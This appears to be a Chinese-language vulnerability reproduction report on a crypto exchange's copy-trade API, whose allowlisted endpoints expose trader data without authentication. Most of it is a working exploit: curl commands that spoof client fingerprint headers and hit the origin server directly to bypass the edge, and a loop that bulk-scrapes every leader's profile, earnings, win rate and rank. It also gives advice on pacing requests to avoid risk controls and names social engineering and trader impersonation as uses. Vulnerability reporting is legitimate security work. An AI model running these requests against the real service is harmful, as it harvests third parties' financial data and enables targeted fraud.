# futures/fapi/user copy-trade 公开白名单越权读取带单员数据

## 结论 / 原理
入口是交易所 H5/APP 的跟单（copy-trade）公开页，防绕过依赖两层：
1. 边缘（阿里云 ESA）按「客户端指纹头」放行；
2. 服务内 Spring Security 按**路径** permitAll。
结果：`/v1/public/copy-trade/**` 下被显式 permitAll 的几条只读接口对匿名完全开放，
`leaderId` 直接作为查询键，服务端不校验调用者身份，也不校验是否本人/是否已登录。
前端那层 33B 的会话门只挡浏览器导航，不挡 API。

## 前置条件
- 无需账号、令牌、Cookie、设备指纹之外的任何凭据。
- 必须带客户端指纹头：`productname: aozx`、`version: 1.6.8`、`tenant-id: 5`、`platform: android`；
  缺头时边缘会直接回 403 或 0 字节（很容易误判成"接口不存在"）。
- 只读 GET，串行间隔 ≥2s（避免风控；本用例 25 发全部正常）。
- 源站直连：`--resolve <domain>:443:<origin_ip>` + `--noproxy '*'` + `-k`；同 IP 多 vhost，Host/SNI 错会假阴性。

## 请求
统一前缀：`/futures/fapi/user/v1/public/copy-trade/`

```bash
C='curl -s --resolve <DOMAIN>:443:<ORIGIN_IP> -k --noproxy "*" --path-as-is
   -H "productname: aozx" -H "version: 1.6.8" -H "tenant-id: 5" -H "platform: android"
   -H "Accept: application/json"'
BASE="https://<DOMAIN>/futures/fapi/user/v1/public/copy-trade"

# 1) 名录首页：拿 leaderId 列表 + 分页标志
$C "$BASE/leader-list-v2"

# 2) 单人档案
$C "$BASE/leader-detail-v2?leaderId=<LEADER_ID>"

# 3) 单人经营统计（收益/回撤/胜率/成交笔数）
$C "$BASE/leader-stats?leaderId=<LEADER_ID>"

# 4) 单人总榜数据（排名/累计利润/胜率）
$C "$BASE/leader-total-stats?leaderId=<LEADER_ID>"
```

批量取值（只读，串行）：
```bash
sleep 2
for id in $(...从上一步 items[].leaderId 取...); do
  $C "$BASE/leader-detail-v2?leaderId=$id"; echo; sleep 2
  $C "$BASE/leader-stats?leaderId=$id";      echo; sleep 2
  $C "$BASE/leader-total-stats?leaderId=$id"; echo; sleep 2
done
```

## 返回结构（脱敏示意）
```
# leader-list-v2 → 200 / ~4.7KB
{"code":0,"msg":"success","data":{"hasPrev":false,"hasNext":true,"items":[
  {"leaderId":2949,"nickName":"<NICK>","days":7,"income":"94872.6867","incomeRate":"2.8739",
   "followerProfit":"0","followerCount":1,"levelName":"<LEVEL>",
   "avatar":"https://<CDN-BUCKET>/common/<ID>.png","followNumber":5}, ... 共 10 条 ]}}

# leader-detail-v2?leaderId=2949 → 200 / 354B
{"code":0,"data":{"nickName":"<NICK>","avatar":"...","leadDays":177,"level":6,
 "followNumber":5,"currentFollowNumber":1,"maxFollowerSize":2000}}

# leader-stats?leaderId=2949 → 200 / 370B
{"code":0,"data":{"totalFollowerCount":5,"totalEarnings":"81247.5551",
 "maxRetraction":0.9338,"winRate":"1","totalTransactions":10}}

# leader-total-stats?leaderId=2949 → 200 / 86B
{"code":0,"data":{"rank":9,"profit":"253011.0530","winRate":"0.9512"}}
```

## 判据
- 成立：HTTP 200 + `code:0` + `data.items[]` 非空，字段是真实业务数据（昵称、收益、跟单人数、头像），
  且 `data.hasNext=true`（可继续翻页扩大采集）；`leaderId` 换成任意已知值仍返回数据。
- 分页：响应里有 hasNext/hasPrev，说明名录可分页批量拉取；**具体分页参数名未在本次素材中确认**，
  复现时回抓前端 bundle 或对 `page/pageNum/pageSize/offset/limit` 做受控试探。

## 阴性对照（用于证明"边界是选择性的"）
```
GET /futures/fapi/user/v1/public/copy-trade/zzqx25795   → 403 / 119B
{"timestamp":"...","status":403,"error":"Forbidden","path":"/v1/public/copy-trade/zzqx25795"}
```
同一前缀下随机路径被服务内 Spring Security 拒 → 说明不是网关整体鉴权失效，而是白名单逐条放行，
报告时按「broken access control / 公开面过宽」定性，不要夸大成"整站未授权"。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 403 且 0 字节 / 无 body | 缺 `productname` 或 `version` 头，被边缘 ESA 拦 |
| 403 + 119B `{"status":403,"error":"Forbidden"}` | 路径拼错，或落到未 permitAll 的兄弟路径（Spring Security） |
| 200 但 `code!=0` | 参数名/取值不对（如 leaderId 非数字） |
| 200 但返回 HTML/登录页 | Host/SNI 打到了别的 vhost 或走了本地代理，需 `--resolve` + `--noproxy '*'` |
| 429 / 间歇 403 | 触发风控，放慢到 ≥3–5s 并降低并发 |

## 影响面
匿名可批量获取带单员（交易员）名录与账户级经营数据：收益、逐日盈亏、收益率、成交额、最大回撤、胜率、排名、头像与粉丝数。
可用于后续定向社工、仿冒带单员、竞品情报；本条为只读信息泄露，无写操作。